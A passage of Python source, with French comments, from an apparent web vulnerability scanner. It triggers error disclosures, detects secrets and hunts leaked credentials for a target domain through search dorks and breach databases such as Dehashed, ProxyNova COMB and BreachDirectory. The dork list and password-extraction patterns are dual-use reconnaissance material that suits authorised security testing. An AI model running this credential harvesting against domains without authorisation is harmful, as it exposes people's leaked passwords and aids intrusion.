        r'(?:password|passwd|secret|token|key|api|auth|todo|fixme|hack|bug|'
        r'vuln|exploit|debug|remove|internal|staging|prod|database|db|sql|'
        r'user|admin|credential|private|confidential)',
        re.I
    )

    pages_to_scan = [state.base_url] + list(state.crawled_urls)[:50]
    seen_comments: Set[str] = set()

    for url in pages_to_scan:
        r = http.get(url, timeout=8, retries=0)
        if not r:
            continue
        body = r.get("body","")
        for m in _HTML_COMMENT_RE.finditer(body):
            comment = m.group(1).strip()
            if len(comment) < 5 or len(comment) > 2000:
                continue
            h = hashlib.md5(comment.encode()).hexdigest()
            if h in seen_comments:
                continue
            seen_comments.add(h)
            if _INTERESTING_COMMENT.search(comment):
                comment_found += 1
                snip = comment[:200].replace('\n',' ')
                state.add(Finding(
                    severity="MOYEN", category="leak",
                    title="HTML Comment — Info sensible",
                    detail=f"Commentaire potentiellement sensible sur {url}",
                    url=url,
                    evidence=snip,
                    remediation="Supprimer tous les commentaires HTML en production. "
                                "Utiliser un minifier qui strip les commentaires.",
                    cvss=CVSS_PRESETS["MOYEN_INFO"],
                ))
                log_vuln("MOYEN", f"HTML comment: {snip[:60]}", detail=url[-50:])
        # Scanner aussi les meta tags (generator, author, etc.)
        for m in re.finditer(r'<meta[^>]+(?:name|property)=["\']([^"\']+)["\'][^>]+content=["\']([^"\']+)["\']',
                              body, re.I):
            name, content = m.group(1).lower(), m.group(2)
            if name in ("generator", "author", "framework", "built-with", "x-powered-by"):
                if content and content not in [t.name for t in state.technologies]:
                    log_info(f"  Meta {name}: {content}")

    if not comment_found:
        log_ok("Aucun commentaire HTML sensible")

    # ── 4. Error Triggering ───────────────────────────────────────
    log_sub("Error Page Triggering — Stack Traces")
    error_found = 0

    # Cibles : params GET connus + formulaires
    error_targets = []
    for ep in state.endpoints[:20]:
        if ep.params:
            for p in ep.params[:3]:
                error_targets.append((ep.url, p, ep.method))
    for url in list(state.crawled_urls)[:20]:
        parsed = urllib.parse.urlparse(url)
        qs = urllib.parse.parse_qs(parsed.query)
        if qs:
            for p in list(qs.keys())[:2]:
                error_targets.append((
                    parsed.scheme+"://"+parsed.netloc+parsed.path, p, "GET"
                ))

    seen_errors: Set[str] = set()

    for base_url, param, method in error_targets[:30]:
        for trigger, trigger_desc in _ERROR_TRIGGERS[:6]:  # limiter les requêtes
            parsed = urllib.parse.urlparse(base_url)
            qs = dict(urllib.parse.parse_qsl(parsed.query))
            qs[param] = trigger
            test_url = (f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
                        f"?{urllib.parse.urlencode(qs)}")
            r = http.get(test_url, timeout=8, retries=0)
            if not r:
                continue
            body = r.get("body","")
            for pat, err_desc, sev in _ERROR_PATTERNS:
                if re.search(pat, body, re.I):
                    key = hashlib.md5((base_url + pat).encode()).hexdigest()
                    if key in seen_errors:
                        continue
                    seen_errors.add(key)
                    error_found += 1
                    snip = _body_snippet(body)
                    state.add(Finding(
                        severity=sev, category="leak",
                        title=f"Error Disclosure — {err_desc}",
                        detail=f"Déclenché par {trigger_desc} sur ?{param}=",
                        url=test_url,
                        evidence=snip,
                        remediation=(
                            "Désactiver l'affichage des erreurs en production. "
                            "Configurer un gestionnaire d'erreur global qui retourne une page générique. "
                            "Ne jamais exposer les stack traces, chemins internes ou versions."
                        ),
                        cvss=CVSS_PRESETS["MOYEN_INFO"] if sev == "MOYEN" else 6.5,
                    ))
                    log_vuln(sev, f"Error: {err_desc} | {test_url[-60:]}")
                    if snip:
                        _console_print(f"       {X.DIM}↳ {snip[:120]}{X.W}")
                    break

    if not error_found:
        log_ok("Aucune stack trace / page d'erreur détaillée")

    # ── 5. Entropy-based secret detection ─────────────────────────
    log_sub("Entropy-Based Secret Detection")
    entropy_found = 0

    # Scanner toutes les réponses JSON/API et les corps de pages
    entropy_targets = []
    for url in list(state.crawled_urls)[:60]:
        parsed = urllib.parse.urlparse(url)
        if any(parsed.path.endswith(x) for x in
               (".json",".xml","/api",".js")) or parsed.query:
            entropy_targets.append(url)
    for ep in state.endpoints[:30]:
        if ep.is_api or "api" in ep.url.lower():
            entropy_targets.append(ep.url)
    entropy_targets = list(dict.fromkeys(entropy_targets))[:40]

    _TOKEN_BOUNDARY = re.compile(r'["\'\s,:{}\[\]()\n]')
    seen_entropy: Set[str] = set()

    for url in entropy_targets:
        r = http.get(url, timeout=8, retries=0)
        if not r or r["status"] != 200:
            continue
        body = r.get("body","")
        # Tokeniser par séparateurs typiques JSON/code
        for token in _TOKEN_BOUNDARY.split(body):
            token = token.strip()
            if not _looks_like_secret(token):
                continue
            # Vérifier que ce n'est pas un faux positif connu
            if any(fp in token.lower() for fp in _LEAK_FP):
                continue
            th = token[:40]
            if th in seen_entropy:
                continue
            seen_entropy.add(th)
            entropy_found += 1
            masked = token[:8] + "..." + token[-4:]
            state.add(Finding(
                severity="HAUT", category="leak",
                title="Secret haute entropie détecté",
                detail=f"Token à haute entropie ({_shannon_entropy(token):.2f} bits/char) dans {url}",
                url=url,
                evidence=masked,
                remediation=(
                    "Révoquer et régénérer immédiatement le secret. "
                    "Ne jamais exposer de secrets dans les réponses API ou le code client. "
                    "Utiliser un gestionnaire de secrets (Vault, AWS Secrets Manager)."
                ),
                cvss=7.5,
            ))
            log_vuln("HAUT", f"Entropie élevée: {masked}", detail=url[-50:])

    if not entropy_found:
        log_ok("Aucun secret haute entropie détecté")

    log_section(f"Leaks — {map_found} source maps | {extra_found} fichiers | "
                f"{comment_found} comments | {error_found} erreurs | {entropy_found} entropy")


def _scan_content_for_secrets(content: str, source_name: str, state,
                               origin: str = "") -> int:
    """Scan un bloc de texte pour tous les patterns de secrets connus. Retourne le nombre trouvé."""
    found = 0
    for pat, label, sev in _LEAK_SECRET_PATTERNS:
        for m in re.finditer(pat, content):
            val = m.group(0)[:100]
            if any(fp in val.lower() for fp in _LEAK_FP):
                continue
            if len(val.strip()) < 8:
                continue
            found += 1
            masked = val[:12] + "..." + val[-4:] if len(val) > 18 else val[:8] + "..."
            state.add(Finding(
                severity=sev, category="leak",
                title=f"{label} — {source_name[:40]}",
                detail=f"Source: {origin or source_name}",
                url="",
                evidence=masked,
                remediation=(
                    "Révoquer et régénérer immédiatement le secret exposé. "
                    "Utiliser des variables d'environnement et un gestionnaire de secrets. "
                    "Scanner le dépôt avec truffleHog/gitleaks pour l'historique git."
                ),
                cvss=CVSS_PRESETS.get("CRITIQUE_LEAK", 9.1) if sev == "CRITIQUE"
                     else CVSS_PRESETS.get("HAUT_JWT", 7.5),
            ))
            log_vuln(sev, f"{label}: {masked}", detail=origin or source_name)
    return found


# ══════════════════════════════════════════════════════════════════
# BREACH / OSINT — Credential Leak Hunting
# ══════════════════════════════════════════════════════════════════

_BREACH_DORKS = [
    ("pastebin",    'site:pastebin.com "{domain}"'),
    ("paste.ee",    'site:paste.ee "{domain}"'),
    ("github-pwd",  'site:github.com "{domain}" password OR secret'),
    ("github-key",  'site:github.com "{domain}" api_key OR apikey OR token'),
    ("gitlab",      'site:gitlab.com "{domain}" password OR secret'),
    ("trello",      'site:trello.com "{domain}" password'),
    ("sql-dump",    '"{domain}" filetype:sql password'),
    ("log-dump",    '"{domain}" filetype:log password OR username'),
    ("email-leak",  '"@{domain}" password OR leaked OR breach'),
    ("s3-bucket",   'site:s3.amazonaws.com "{domain}"'),
    ("gcs-bucket",  'site:storage.googleapis.com "{domain}"'),
    ("azure-blob",  'site:blob.core.windows.net "{domain}"'),
    ("env-files",   '"{domain}" ext:env OR ext:yml secret OR password'),
    ("shodan-dork", 'hostname:"{domain}" port:22,3389,3306,5432,6379,27017'),
]


def _ext_get(url, extra_headers=None, timeout=15):
    """GET to an external URL. Returns (status_code, body_bytes)."""
    h = {"User-Agent": "WebVulnHunter/8.0-osint"}
    if extra_headers:
        h.update(extra_headers)
    try:
        req = urllib.request.Request(url, headers=h)
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, b""
    except Exception:
        return 0, b""


def _hibp_domain(domain, api_key):
    """HIBP v3 /breacheddomain/{domain}. Returns {user_prefix: [breach_names]} or {}."""
    url = f"https://haveibeenpwned.com/api/v3/breacheddomain/{urllib.parse.quote(domain)}"
    st, body = _ext_get(url, {"hibp-api-key": api_key})
    if st == 200:
        try:
            return json.loads(body)
        except Exception:
            return {}
    if st == 401:
        return {"_err": "Clé HIBP invalide (401)"}
    if st == 429:
        return {"_err": "Rate limit HIBP — réessayer plus tard"}
    return {}


def _hibp_account(email, api_key):
    """HIBP v3 /breachedaccount/{email}. Returns list of breach names."""
    url = (f"https://haveibeenpwned.com/api/v3/breachedaccount/"
           f"{urllib.parse.quote(email)}?truncateResponse=false")
    time.sleep(1.6)  # HIBP enforces ≥1500ms between requests
    st, body = _ext_get(url, {"hibp-api-key": api_key})
    if st == 200:
        try:
            return [b.get("Name", "?") for b in json.loads(body)]
        except Exception:
            return []
    return []


def _psbdmp_search(keyword):
    """Search psbdmp.ws (free pastebin archive API) for keyword. Returns list of dicts."""
    url = f"https://psbdmp.ws/api/v1/search/{urllib.parse.quote(keyword)}"
    st, body = _ext_get(url)
    if st == 200:
        try:
            return json.loads(body).get("data", [])[:20]
        except Exception:
            return []
    return []


def _github_code_search(query, token=None):
    """GitHub code search API. Returns list of {repo, path, html_url}."""
    headers = {}
    if token:
        headers["Authorization"] = f"token {token}"
    url = (f"https://api.github.com/search/code"
           f"?q={urllib.parse.quote(query)}&per_page=5")
    st, body = _ext_get(url, headers)
    if st == 200:
        try:
            items = json.loads(body).get("items", [])
            return [{"repo": i.get("repository", {}).get("full_name", ""),
                     "path": i.get("path", ""),
                     "html_url": i.get("html_url", "")} for i in items]
        except Exception:
            return []
    return []


def _pwned_password(password):
    """k-anonymity SHA1 check via HIBP Pwned Passwords. Returns occurrence count."""
    sha1 = hashlib.sha1(password.encode("utf-8", "replace")).hexdigest().upper()
    prefix, suffix = sha1[:5], sha1[5:]
    st, body = _ext_get(
        f"https://api.pwnedpasswords.com/range/{prefix}",
        {"Add-Padding": "true"},
    )
    if st == 200:
        for line in body.decode("ascii", "ignore").splitlines():
            h, _, cnt = line.partition(":")
            if h.strip() == suffix:
                try:
                    return int(cnt.strip())
                except Exception:
                    return 1
    return 0


def _dehashed_search(query, dh_email, dh_key):
    """Dehashed API search. Returns list of result entries."""
    creds = base64.b64encode(f"{dh_email}:{dh_key}".encode()).decode()
    url = (f"https://api.dehashed.com/search"
           f"?query={urllib.parse.quote(query)}&size=10")
    st, body = _ext_get(url, {
        "Authorization": f"Basic {creds}",
        "Accept": "application/json",
    })
    if st == 200:
        try:
            return json.loads(body).get("entries", []) or []
        except Exception:
            return []
    return []


def _breach_extract_emails(state):
    """Pull emails matching @{domain} from scan findings."""
    pat = re.compile(r'[a-zA-Z0-9_.+%-]+@' + re.escape(state.domain), re.I)
    emails = set()
    for f in state.findings:
        for src in (f.detail, f.title, f.evidence):
            if src:
                for m in pat.finditer(src):
                    emails.add(m.group(0).lower())
    return emails


def _breach_extract_passwords(state):
    """Extract candidate passwords spotted in findings (comments, error pages)."""
    pwd_re = re.compile(
        r'(?:password|passwd|pass|pwd|secret)\s*[=:]\s*["\']?'
        r'([^\s"\'<>&;,\n]{4,40})', re.I)
    fp = {"example", "test", "placeholder", "changeme", "xxxx", "****",
          "xxxxxxxx", "null", "none", "empty", "todo", "password", "secret"}
    found = set()
    for finding in state.findings:
        for src in (finding.detail, finding.evidence):
            if src:
                for m in pwd_re.finditer(src):
                    p = m.group(1).strip()
                    if p and len(p) >= 4 and not any(t in p.lower() for t in fp):
                        found.add(p)
    return found


def _crtsh_emails(domain):
    """crt.sh — extrait les emails depuis les certificats SSL (gratuit, sans clé)."""
    url = f"https://crt.sh/?q=%.{urllib.parse.quote(domain)}&output=json"
    st, body = _ext_get(url, {"Accept": "application/json"})
    if st != 200:
        return []
    emails = set()
    try:
        for entry in json.loads(body):
            for field in ("name_value", "common_name"):
                val = entry.get(field, "")
                # cert SANs can contain emails
                for part in val.replace("\\n", "\n").split("\n"):
                    part = part.strip()
                    if "@" in part and domain.lower() in part.lower():
                        emails.add(part.lower())
    except Exception:
        pass
    return list(emails)[:30]


def _leakcheck_public(email):
    """LeakCheck.io public endpoint (gratuit, ~3 req/jour sans clé).
    Retourne dict {found, sources} ou {}."""
    url = f"https://leakcheck.io/api/public?check={urllib.parse.quote(email)}"
    st, body = _ext_get(url, {"Accept": "application/json"})
    if st == 200:
        try:
            return json.loads(body)
        except Exception:
            return {}
    return {}


def _leakix_search(domain):
    """LeakIX — services exposés/leakés (gratuit sans clé, résultats limités).
    Retourne liste de {event_type, host, summary, tags}."""
    url = (f"https://leakix.net/search?scope=leak"
           f"&q={urllib.parse.quote(domain)}&page=0")
    st, body = _ext_get(url, {"Accept": "application/json",
                              "api-key": ""})
    if st == 200:
        try:
            data = json.loads(body)
            return data if isinstance(data, list) else []
        except Exception:
            return []
    return []


def _hunter_domain_search(domain, api_key):
    """Hunter.io domain search — trouve tous les emails d'un domaine.
    25 recherches/mois gratuites. Retourne liste d'emails."""
    params = urllib.parse.urlencode({"domain": domain, "api_key": api_key,
                                     "limit": 20})
    st, body = _ext_get(
        f"https://api.hunter.io/v2/domain-search?{params}")
    if st == 200:
        try:
            data = json.loads(body)
            emails_data = data.get("data", {}).get("emails", [])
            return [{"email": e.get("value", ""),
                     "type": e.get("type", ""),
                     "confidence": e.get("confidence", 0),
                     "sources": len(e.get("sources", []))}
                    for e in emails_data]
        except Exception:
            return []
    return []


def _shodan_domain(domain, api_key):
    """Shodan DNS/domain search — IPs, ports exposés, CVEs.
    Compte gratuit: limité mais fonctionnel. Retourne dict."""
    params = urllib.parse.urlencode({"key": api_key})
    st, body = _ext_get(
        f"https://api.shodan.io/dns/domain/{urllib.parse.quote(domain)}?{params}")
    if st == 200:
        try:
            return json.loads(body)
        except Exception:
            return {}
    return {}


def _shodan_host_search(query, api_key, max_results=5):
    """Shodan host search — trouve services exposés liés au domaine."""
    params = urllib.parse.urlencode({"key": api_key, "query": query,
                                     "minify": "true"})
    st, body = _ext_get(
        f"https://api.shodan.io/shodan/host/search?{params}")
    if st == 200:
        try:
            matches = json.loads(body).get("matches", [])
            return [{"ip": m.get("ip_str", ""),
                     "port": m.get("port", 0),
                     "product": m.get("product", ""),
                     "version": m.get("version", ""),
                     "vulns": list(m.get("vulns", {}).keys())[:5]}
                    for m in matches[:max_results]]
        except Exception:
            return []
    return []


def _breachdir_search(term, rapidapi_key):
    """BreachDirectory via RapidAPI (50 req/mois gratuit).
    Retourne dict {found, result:[{sources,password,sha1,hash}]}."""
    url = f"https://breachdirectory.p.rapidapi.com/?func=auto&term={urllib.parse.quote(term)}"
    st, body = _ext_get(url, {
        "X-RapidAPI-Key": rapidapi_key,
        "X-RapidAPI-Host": "breachdirectory.p.rapidapi.com",
    })
    if st == 200:
        try:
            return json.loads(body)
        except Exception:
            return {}
    return {}


def _scylla_search(term):
    """Scylla.sh breach DB (gratuit, sans clé). Retourne liste de records."""
    url = f"https://scylla.sh/search?q={urllib.parse.quote(term)}&size=10"
    st, body = _ext_get(url, {"Accept": "application/json"})
    if st == 200:
        try:
            data = json.loads(body)
            return data if isinstance(data, list) else []
        except Exception:
            return []
    return []


def _emailrep_check(email):
    """EmailRep.io — réputation email + flag breach (gratuit, ~10/jour sans clé)."""
    st, body = _ext_get(f"https://emailrep.io/{urllib.parse.quote(email)}",
                        {"Accept": "application/json"})
    if st == 200:
        try:
            return json.loads(body)
        except Exception:
            return {}
    return {}


def _proxynova_comb(email):
    """ProxyNova COMB — 3.2B credentials leakés (gratuit, sans clé)."""
    url = f"https://api.proxynova.com/comb?query={urllib.parse.quote(email)}"
    st, body = _ext_get(url)
    if st == 200:
        try:
            return json.loads(body)
        except Exception:
            return {}
    return {}


def _intelx_phonebook(query, api_key, max_results=20):
    """IntelligenceX phonebook search (clé gratuite sur intelx.io).
    Retourne liste de sélecteurs (emails, domaines, URLs)."""
    # Étape 1 : lancer la recherche
    payload = json.dumps({
        "term": query, "maxresults": max_results, "media": 0,
        "target": 0, "timeout": 20, "datefrom": "", "dateto": "",
        "terminate": [], "sort": 4,
    }).encode()
    try:
        req = urllib.request.Request(
            "https://2.intelx.io/phonebook/search",
            data=payload,
            headers={"x-key": api_key, "Content-Type": "application/json"},
            method="POST")
        with urllib.request.urlopen(req, timeout=20) as resp:
            search_id = json.loads(resp.read()).get("id", "")
    except Exception:
        return []
    if not search_id:
        return []
    # Étape 2 : récupérer les résultats
    time.sleep(3)
    params = urllib.parse.urlencode({"k": api_key, "id": search_id, "limit": max_results})
    st, body = _ext_get(
        f"https://2.intelx.io/phonebook/search/result?{params}",
        {"x-key": api_key})
    if st == 200:
        try:
            return json.loads(body).get("selectors", [])
        except Exception:
            return []
    return []


_DORK_CRED_RE = re.compile(
    r'password|passwd|pass\s*[:=]|token\s*[:=]|api[_\-]?key|secret\s*[:=]|'
    r'credentials|leaked|breach|dump|hacked|plaintext|cleartext',
    re.I)


def _dork_search_ddg(query, max_results=5):
    """DuckDuckGo HTML search (free, no key). Returns [{title,url,snippet}]."""
    data = urllib.parse.urlencode({"q": query, "b": "", "kl": "en-us"}).encode()
    hdrs = {
        "User-Agent": ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
                       "Chrome/120.0 Safari/537.36"),
        "Content-Type": "application/x-www-form-urlencoded",
        "Accept": "text/html",
        "Accept-Language": "en-US,en;q=0.9",
    }
    try:
        req = urllib.request.Request(
            "https://html.duckduckgo.com/html/", data=data, headers=hdrs, method="POST")
        with urllib.request.urlopen(req, timeout=20) as resp:
            raw = resp.read().decode("utf-8", "ignore")
    except Exception:
        return []

    tag_re = re.compile(r'<[^>]+>')
    link_re = re.compile(
        r'<a[^>]+class="result__a"[^>]*href="([^"]*)"[^>]*>(.*?)</a>', re.S)
    snip_re = re.compile(
        r'<a[^>]+class="result__snippet"[^>]*>(.*?)</a>', re.S)

    raw_links = link_re.findall(raw)
    raw_snips = [tag_re.sub("", s).strip() for s in snip_re.findall(raw)]
    results = []
    for i, (href, raw_title) in enumerate(raw_links[:max_results]):
        if "uddg=" in href:
            try:
                actual = urllib.parse.unquote(href.split("uddg=")[1].split("&")[0])
            except Exception:
                actual = href
        elif href.startswith("http"):
            actual = href
        else:
            continue
        title = tag_re.sub("", raw_title).strip()
        if actual and title:
            results.append({
                "title": title,
                "url": actual,
                "snippet": raw_snips[i] if i < len(raw_snips) else "",
            })
    return results


def _dork_search_google(query, api_key, cx_id, max_results=5):
    """Google Custom Search API v1 (--google-key + --google-cx). Returns [{title,url,snippet}]."""
    params = urllib.parse.urlencode({
        "key": api_key, "cx": cx_id,
        "q": query, "num": min(max_results, 10),
    })
    st, body = _ext_get(f"https://www.googleapis.com/customsearch/v1?{params}")
    if st == 200:
        try:
            return [{"title": i.get("title", ""),
                     "url": i.get("link", ""),
                     "snippet": i.get("snippet", "")[:200]}
                    for i in json.loads(body).get("items", [])]
        except Exception:
            return []
    return []


def _dork_search_bing(query, api_key, max_results=5):
    """Bing Web Search API v7 (--bing-key). Returns [{title,url,snippet}]."""
    params = urllib.parse.urlencode({"q": query, "count": min(max_results, 10)})
    st, body = _ext_get(
        f"https://api.bing.microsoft.com/v7.0/search?{params}",
        {"Ocp-Apim-Subscription-Key": api_key})
    if st == 200:
        try:
            items = json.loads(body).get("webPages", {}).get("value", [])
            return [{"title": i.get("name", ""),
                     "url": i.get("url", ""),
                     "snippet": i.get("snippet", "")[:200]}
                    for i in items]
        except Exception:
            return []
    return []


def mod_breach(state, http, tor,
               hibp_key=None, github_token=None,
               dehashed_email=None, dehashed_key=None,
               google_key=None, google_cx=None, bing_key=None,
               intelx_key=None, hunter_key=None,
               shodan_key=None, rapidapi_key=None):
    """
    OSINT / Breach Hunting — 16 sous-modules :
      Gratuit sans clé  : 2,5,6(DDG),7,8,9,11,12,13
      Clé gratuite      : 1(HIBP),3(GitHub),10(IntelX),14(Hunter),15(Shodan),16(BreachDir)
      Payant            : 4(Dehashed)

      1.  HIBP domain + account check       (--hibp-key)
      2.  psbdmp.ws paste archive           (gratuit)
      3.  GitHub code search                (--github-token)
      4.  Dehashed                          (--dehashed-email + --dehashed-key)
      5.  Pwned Passwords k-anon            (gratuit)
      6.  Dork search                       (DDG gratuit / --google-key / --bing-key)
      7.  Scylla.sh                         (gratuit)
      8.  EmailRep.io                       (gratuit)
      9.  ProxyNova COMB 3.2B              (gratuit)
      10. IntelligenceX phonebook          (--intelx-key, gratuit sur inscription)
      11. crt.sh email harvest             (gratuit)
      12. LeakCheck.io public              (gratuit, 3/jour)
      13. LeakIX exposed services          (gratuit)
      14. Hunter.io domain emails          (--hunter-key, 25/mois gratuit)
      15. Shodan domain + host search      (--shodan-key, gratuit)
      16. BreachDirectory RapidAPI         (--rapidapi-key, 50/mois gratuit)
    """
    log_section("MODULE BREACH — OSINT / Credential Leak Hunting")
    domain = state.domain

    # Pre-collect from existing scan findings
    known_emails    = list(_breach_extract_emails(state))[:8]
    known_passwords = list(_breach_extract_passwords(state))[:10]

    # Each sub returns (buf, findings, found, extras_dict)
    def _sub(b, t):           b.append(("sub",  t))
    def _info(b, t):          b.append(("info", t))
    def _vuln(b, s, t, d=""): b.append(("vuln", s, t, d))
    def _f(fl, *a, **kw):     fl.append(Finding(*a, **kw))

    def _flush(buf, findings):
        for e in buf:
            if   e[0] == "sub":  log_sub(e[1])
            elif e[0] == "info": log_info(e[1])
            elif e[0] == "vuln": log_vuln(e[1], e[2], detail=e[3])
        for f in findings:
            state.add(f)

    def s1_hibp():
        b, fl, found = [], [], False
        _sub(b, "1/16 · Have I Been Pwned (HIBP)")
        if not hibp_key:
            _info(b, "  [!] --hibp-key non fourni — https://haveibeenpwned.com/API/Key")
            return b, fl, found, {}
        breached = _hibp_domain(domain, hibp_key)
        if "_err" in breached:
            _info(b, f"  HIBP erreur: {breached['_err']}")
        elif breached:
            total = len(breached)
            _vuln(b, "CRITIQUE", f"HIBP: {total} compte(s) @{domain} dans des breaches")
            _f(fl, "CRITIQUE", "breach",
               f"Comptes @{domain} compromis dans {total} breach(es) HIBP",
               detail=", ".join(f"{u}@{domain}→[{','.join(bl[:3])}]"
                                for u, bl in list(breached.items())[:6]),
               url=f"https://haveibeenpwned.com/api/v3/breacheddomain/{urllib.parse.quote(domain)}",
               remediation="Forcer le changement de mot de passe, activer MFA",
               cvss=CVSS_PRESETS["CRITIQUE_BREACH"])
            found = True
            for user, blist in list(breached.items())[:8]:
                _info(b, f"  → {user}@{domain}  breaches: {', '.join(blist[:5])}")
            if total > 8:
                _info(b, f"  … +{total - 8} autres comptes")
            for email in known_emails[:5]:
                blist = _hibp_account(email, hibp_key)
                if blist:
                    _vuln(b, "CRITIQUE", f"HIBP: {email} dans {len(blist)} breach(es)",
                          ", ".join(blist[:6]))
                    found = True
        else:
            _info(b, f"  HIBP: {domain} non trouvé dans les breaches publics")
        return b, fl, found, {}

    def s2_paste():
        b, fl, found = [], [], False
        _sub(b, "2/16 · Paste Sites (psbdmp.ws)")
        pastes = _psbdmp_search(domain)
        if pastes:
            ids_preview = ", ".join(f"https://pastebin.com/{p.get('id','?')}" for p in pastes[:5])
            _vuln(b, "HAUT", f"Paste: {len(pastes)} paste(s) mentionnent {domain}", ids_preview)
            _f(fl, "HAUT", "breach", f"{domain} référencé dans {len(pastes)} paste(s) publics",
               detail=ids_preview,
               url=f"https://psbdmp.ws/api/v1/search/{urllib.parse.quote(domain)}",
               remediation="Analyser chaque paste pour identifier les credentials exposés",
               cvss=CVSS_PRESETS["HAUT_BREACH"])
            found = True
            for p in pastes[:6]:
                _info(b, f"  → https://pastebin.com/{p.get('id','?')}"
                         f"  [{p.get('date','?')}]  tags={p.get('tags','')}")
        else:
            _info(b, f"  Paste sites: aucun résultat pour {domain}")
        return b, fl, found, {}

    def s3_github():
        b, fl, found = [], [], False
        _sub(b, "3/16 · GitHub code search")
        gh_hits = []
        for q, label in [(f'"{domain}" password', "password"),
                         (f'"{domain}" api_key OR secret OR token', "secret/token")]:
            for item in _github_code_search(q, token=github_token):
                key = f"{item['repo']}/{item['path']}"
                if key not in [x[0] for x in gh_hits]:
                    gh_hits.append((key, item["html_url"], label))
            time.sleep(2.5)
        if gh_hits:
            _vuln(b, "CRITIQUE", f"GitHub: {len(gh_hits)} fichier(s) exposant des credentials")
            _f(fl, "CRITIQUE", "breach",
               f"Credentials {domain} exposés sur GitHub ({len(gh_hits)} fichiers)",
               detail="\n".join(f"{k} [{l}] → {u}" for k, u, l in gh_hits[:8]),
               url=gh_hits[0][1],
               remediation="Révoquer immédiatement. git-filter-repo. Rotation de clés.",
               cvss=CVSS_PRESETS["CRITIQUE_BREACH"])
            found = True
            for key, url, label in gh_hits[:5]:
                _info(b, f"  → [{label}] {key}"); _info(b, f"      {url}")
        elif not github_token:
            _info(b, "  GitHub: rate limit possible sans --github-token")
        else:
            _info(b, f"  GitHub: aucune fuite détectée pour {domain}")
        return b, fl, found, {}

    def s4_dehashed():
        b, fl, found = [], [], False
        _sub(b, "4/16 · Dehashed")
        if not (dehashed_email and dehashed_key):
            _info(b, "  [!] --dehashed-email / --dehashed-key non fournis")
            return b, fl, found, {}
        dh = _dehashed_search(f"domain:{domain}", dehashed_email, dehashed_key)
        if dh:
            _vuln(b, "CRITIQUE", f"Dehashed: {len(dh)} credential(s) pour {domain}")
            _f(fl, "CRITIQUE", "breach",
               f"Credentials {domain} dans Dehashed ({len(dh)} entrées)",
               detail="\n".join(
                   f"{r.get('email','?')}"
                   f" hash:{(r.get('hashed_password') or r.get('password','?'))[:40]}"
                   for r in dh[:8]),
               url=f"https://api.dehashed.com/search?query={urllib.parse.quote(f'domain:{domain}')}&size=10",
               remediation="Forcer la réinitialisation de tous les comptes compromis",
               cvss=CVSS_PRESETS["CRITIQUE_BREACH"])
            found = True
            for r in dh[:5]:
                ph = (r.get("hashed_password") or r.get("password") or "?")[:40]
                _info(b, f"  → {r.get('email','?')}  hash: {ph}")
        else:
            _info(b, f"  Dehashed: aucun résultat pour {domain}")
        return b, fl, found, {}

    def s5_pwned():
        b, fl, found = [], [], False
        _sub(b, "5/16 · Pwned Passwords (k-anonymity HIBP)")
        if not known_passwords:
            _info(b, "  Aucun mot de passe extrait des findings")
            return b, fl, found, {}
        _info(b, f"  {len(known_passwords)} candidat(s) extrait(s) des findings...")
        for pwd in known_passwords[:10]:
            count = _pwned_password(pwd)
            masked = pwd[:2] + "*" * max(len(pwd) - 2, 0)
            if count > 0:
                _vuln(b, "CRITIQUE", f"Pwned: mot de passe vu {count:,}× dans HIBP",
                      f"Masqué: {masked}")
                sha1_prefix = hashlib.sha1(pwd.encode("utf-8", "replace")).hexdigest().upper()[:5]
                _f(fl, "CRITIQUE", "breach",
                   f"Mot de passe compromis ({count:,}× dans HIBP)",
                   detail=f"Masqué: {masked} — trouvé dans les findings de {domain}",
                   url=f"https://api.pwnedpasswords.com/range/{sha1_prefix}",
                   remediation="Changer immédiatement, activer MFA",
                   cvss=CVSS_PRESETS["CRITIQUE_BREACH"])
                found = True
            else:
                _info(b, f"  ✓ {masked!r} — non trouvé dans HIBP pwned passwords")
            time.sleep(0.6)
        return b, fl, found, {}

    def s6_dorks():
        b, fl, found = [], [], False
        use_google = bool(google_key and google_cx)
        use_bing   = bool(bing_key)
        engine     = "Google CSE" if use_google else ("Bing" if use_bing else "DuckDuckGo (gratuit)")
        req_delay  = 1.2 if (use_google or use_bing) else 3.5
        _sub(b, f"6/16 · Dork Search [{engine}] — {len(_BREACH_DORKS)} requêtes (parallèle)")
        dork_lines = [(lbl, tpl.replace("{domain}", domain)) for lbl, tpl in _BREACH_DORKS]
        all_results = []
        sem = threading.Semaphore(2 if not (use_google or use_bing) else 5)
        def _one(args):
            label, dork = args
            with sem:
                if use_google: hits = _dork_search_google(dork, google_key, google_cx)
                elif use_bing: hits = _dork_search_bing(dork, bing_key)
                else:          hits = _dork_search_ddg(dork)
                time.sleep(req_delay)
            return label, dork, hits
        order = {(lbl, d): i for i, (lbl, d) in enumerate(dork_lines)}
        with ThreadPoolExecutor(max_workers=5) as dp:
            raw = list(dp.map(_one, dork_lines))
        raw.sort(key=lambda x: order.get((x[0], x[1]), 999))
        for label, dork, hits in raw:
            if hits:
                _info(b, f"  [{label}] ▸ {len(hits)} résultat(s)  dork: {dork[:60]}")
                for r in hits:
                    sensitive = bool(_DORK_CRED_RE.search(r["title"] + " " + r["snippet"]))
                    flag = "⚠ " if sensitive else "  "
                    _info(b, f"    {flag}{r['title'][:70]}")
                    _info(b, f"       {r['url']}")
                    if r["snippet"]: _info(b, f"       {r['snippet'][:110]}")
                    if sensitive:
                        _vuln(b, "HAUT", f"Dork [{label}]: contenu sensible détecté",
                              f"{r['url']}\n{r['snippet'][:250]}")
                        _f(fl, "HAUT", "breach",
                           f"Dork [{label}]: contenu sensible exposé publiquement",
                           detail=f"URL: {r['url']}\nSnippet: {r['snippet'][:250]}",
                           url=r['url'],
                           remediation="Supprimer / dépublier. Révoquer les credentials.",
                           cvss=CVSS_PRESETS["HAUT_BREACH"])
                        found = True
                all_results.extend(hits)
            else:
                _info(b, f"  [{label}] — aucun résultat")
        dork_path = Path(state.output_dir) / "dorks.txt"
        try:
            with open(dork_path, "w") as fh:
                fh.write(f"# WebVulnHunter — Dork Results — {domain}"
                         f" — {datetime.now().strftime('%Y-%m-%d')} — {engine}\n\n")
                for lbl, dork in dork_lines:
                    fh.write(f"# {lbl}\n{dork}\n\n")
                if all_results:
                    fh.write("\n# ── RÉSULTATS ──\n\n")
                    for r in all_results:
                        tag = " [SENSIBLE]" if _DORK_CRED_RE.search(r["title"]+r["snippet"]) else ""
